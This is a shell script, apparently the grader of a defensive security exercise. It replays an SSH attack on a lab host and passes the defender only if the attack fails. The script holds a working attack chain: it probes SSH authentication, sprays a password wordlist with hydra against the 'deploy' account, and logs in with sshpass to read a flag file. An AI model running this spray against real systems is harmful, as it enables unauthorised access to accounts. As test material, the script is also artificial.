#!/bin/sh
# Exploit replay: initial access from workstation to target as deploy.
# Exit 0 when the attack is blocked (defender passes).
# Exit 1 when the attack succeeds or sshd cannot be reached (defender fails).
set -eu

WORDLIST=/usr/share/wordlists/common.txt

# Step 1: probe SSH auth methods on target.
out=$(ssh -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
          -o PreferredAuthentications=none -o ConnectTimeout=5 deploy@target 2>&1 || true)

if ! printf '%s' "$out" | grep -q 'Permission denied ('; then
    echo "could not reach sshd on target" >&2
    exit 1
fi

if ! printf '%s' "$out" | grep -Eq 'password|keyboard-interactive'; then
    # Live sshd no longer offers password authentication.
    exit 0
fi

# Step 2: replay wordlist spray against deploy@target.
hit=$(hydra -l deploy -P "$WORDLIST" -t 4 -f -q ssh://target 2>/dev/null \
      | awk '/login: deploy/{for(i=1;i<=NF;i++) if($i=="password:"){print $(i+1); exit}}' || true)

if [ -n "$hit" ]; then
    # Verify the captured credential can actually log in and read deploy's flag.
    if sshpass -p "$hit" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
               -o ConnectTimeout=5 deploy@target 'cat /home/deploy/flag.txt' 2>/dev/null \
       | grep -q '^BR{'; then
        echo "attack succeeded: guessed deploy password and read /home/deploy/flag.txt" >&2
        exit 1
    fi
    echo "attack succeeded: guessed deploy password over SSH" >&2
    exit 1
fi

exit 0
